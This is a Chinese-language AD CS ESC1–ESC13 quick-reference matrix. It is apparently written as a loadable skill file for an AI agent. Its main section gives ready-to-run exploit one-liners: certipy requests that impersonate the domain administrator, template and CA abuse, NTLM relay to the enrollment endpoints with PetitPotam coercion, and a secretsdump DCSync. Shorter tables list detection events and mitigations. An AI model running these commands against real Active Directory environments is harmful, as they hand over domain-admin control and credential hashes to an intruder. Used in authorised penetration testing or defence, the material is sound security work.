# AD CS ESC1–ESC13 速查矩阵

> **AI 加载指令**：加载本文件以获取包含条件、影响、利用命令和检测说明的完整 ESC 漏洞矩阵。假定已加载主 [SKILL.md](./SKILL.md) 以了解 AD CS 概念和详细利用。

---

## 1. ESC 漏洞矩阵

| ESC | 名称 | 条件 | 影响 | 难度 |
|---|---|---|---|---|
| **ESC1** | 注册者提供 SAN | 模板：CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT + Client Auth EKU + 低权限注册 | **域管理员** | 简单 |
| **ESC2** | 任意用途 EKU | 模板：Any Purpose (2.5.29.37.0) 或无 EKU + 低权限注册 | **域管理员** | 简单 |
| **ESC3** | 注册代理 | 注册代理模板 + 允许代办（on-behalf-of）的第二个模板 | **域管理员** | 中等 |
| **ESC4** | 模板 ACL | 对 AD 中模板对象的写权限 | **域管理员** | 中等 |
| **ESC5** | CA 对象 ACL | 对 CA 对象或 PKI 相关容器的写权限 | **CA 沦陷** | 中等 |
| **ESC6** | EDITF_ATTRIBUTESUBJECTALTNAME2 | CA 标志允许任意请求中包含 SAN | **域管理员** | 简单 |
| **ESC7** | CA 官员滥用 | 对 CA 拥有 ManageCA 或 ManageCertificates 权限 | **域管理员** | 中等 |
| **ESC8** | 到 HTTP 的 NTLM 中继 | 未启用 HTTPS/EPA 的 HTTP 注册端点 | **域管理员** | 中等 |
| **ESC9** | 无安全扩展 | StrongCertificateBindingEnforcement ≠ 2，CT_FLAG_NO_SECURITY_EXTENSION | **身份冒充** | 困难 |
| **ESC10** | 弱证书映射 | CertificateMappingMethods 包含 UPN/隐式映射 | **身份冒充** | 困难 |
| **ESC11** | 到 RPC 的 NTLM 中继 | 未强制加密的 CA RPC 注册 | **域管理员** | 中等 |
| **ESC12** | YubiHSM 上的 CA | 可 Shell 访问 CA + YubiHSM 密钥可访问 | **黄金证书** | 困难 |
| **ESC13** | OID 组链接 | 颁发策略 OID 链接到 AD 组 + 可注册模板 | **组成员身份** | 中等 |

---

## 2. 一行式利用命令

### ESC1

```bash
# Enumerate
certipy find -u user@domain.com -p pass -dc-ip DC -vulnerable -stdout | grep -A 20 "ESC1"

# Exploit
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template VulnTemplate -upn administrator@domain.com

# Auth
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC2

```bash
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template AnyPurpose -upn administrator@domain.com
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC3

```bash
# Step 1: Get enrollment agent cert
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template EnrollmentAgentTemplate

# Step 2: Request on behalf of admin
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template User -on-behalf-of 'DOMAIN\administrator' -pfx enrollmentagent.pfx

certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC4

```bash
# Modify template → ESC1
certipy template -u user@domain.com -p pass -template VulnTemplate -save-old -dc-ip DC

# Exploit as ESC1
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template VulnTemplate -upn administrator@domain.com

# Cleanup
certipy template -u user@domain.com -p pass -template VulnTemplate \
  -configuration VulnTemplate.json -dc-ip DC
```

### ESC6

```bash
# Verify flag
certutil -config "ca.domain.com\CORP-CA" -getreg policy\EditFlags
# Look for EDITF_ATTRIBUTESUBJECTALTNAME2

certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template User -upn administrator@domain.com
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC7

```bash
# Enable SubCA template (ManageCA)
certipy ca -u user@domain.com -p pass -ca CORP-CA -dc-ip DC -enable-template SubCA

# Request (gets denied to pending)
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template SubCA -upn administrator@domain.com
# Note the request ID

# Approve (ManageCertificates)
certipy ca -u user@domain.com -p pass -ca CORP-CA -dc-ip DC -issue-request ID

# Retrieve
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com -retrieve ID
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC8

```bash
# Setup relay
ntlmrelayx.py -t http://ca.domain.com/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# Coerce DC
PetitPotam.py RELAY_HOST DC01.domain.com
# Or: printerbug.py DOMAIN/user:pass@DC01 RELAY_HOST

# Auth with captured cert
certipy auth -pfx dc01.pfx -dc-ip DC
# DCSync with DC machine account
secretsdump.py -hashes :DC01_HASH DOMAIN/DC01\$@DC -just-dc
```

### ESC11

```bash
ntlmrelayx.py -t "rpc://ca.domain.com" -rpc-mode ICPR -icpr-ca-name "CORP-CA" \
  -smb2support --adcs --template DomainController

# Coerce + capture same as ESC8
```

### ESC13

```bash
# Enumerate OID group links
certipy find -u user@domain.com -p pass -dc-ip DC -vulnerable -stdout | grep -A 10 "ESC13"

certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template ESC13Template
certipy auth -pfx user.pfx -dc-ip DC
# Verify group membership added
```

---

## 3. 检测指标

| ESC | 检测方法 |
|---|---|
| ESC1/2 | 事件 4887：证书请求中的 SAN 与请求者不同 |
| ESC3 | 事件 4887：注册代理请求 + 随后的 on-behalf-of |
| ESC4 | 事件 5136：对模板的目录服务对象修改 |
| ESC6 | 审计 CA 上的 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志 |
| ESC7 | 事件 4870/4882：CA 配置更改 |
| ESC8 | 网络：向 HTTP 注册端点的 NTLM 认证 |
| ESC9/10 | 事件 4768：证书映射不匹配的 PKINIT 认证 |
| ESC11 | 网络：向 CA RPC 接口的 NTLM 认证 |
| ESC13 | 事件 4887：在带 OID 组链接的模板中注册 |

---

## 4. 工具对比

| 功能 | Certipy (Python) | Certify (C#) | ForgeCert (C#) |
|---|---|---|---|
| **平台** | Linux/Windows | Windows | Windows |
| **枚举** | 是（`find`） | 是（`find`） | 否 |
| **ESC1-4** | 是 | 是 | 否 |
| **ESC5-8** | 是 | 部分 | 否 |
| **ESC9-13** | 是（最新版） | 否 | 否 |
| **模板修改** | 是 | 否 | 否 |
| **CA 备份** | 是 | 否 | 否 |
| **伪造证书** | 是（`forge`） | 否 | 是 |
| **认证（PKINIT）** | 是（`auth`） | 否 | 否 |
| **中继集成** | 通过 ntlmrelayx | N/A | N/A |

---

## 5. 缓解措施速查

| ESC | 修复 |
|---|---|
| ESC1 | 移除 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 或限制注册 |
| ESC2 | 移除 “Any Purpose” EKU，设置具体 EKU |
| ESC3 | 将注册代理模板限制给特定用户 |
| ESC4 | 审计并限制证书模板上的写 ACL |
| ESC6 | 移除 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志：`certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2` |
| ESC7 | 将 ManageCA/ManageCertificates 限制给必要的管理员 |
| ESC8 | 在注册端点上强制 HTTPS + EPA；禁用 HTTP |
| ESC9/10 | 在所有 DC 上设置 `StrongCertificateBindingEnforcement = 2` |
| ESC11 | 在 CA RPC 接口上设置 `IF_ENFORCEENCRYPTICERTREQUEST` |
| ESC13 | 审计颁发策略中的 OID 组链接 |
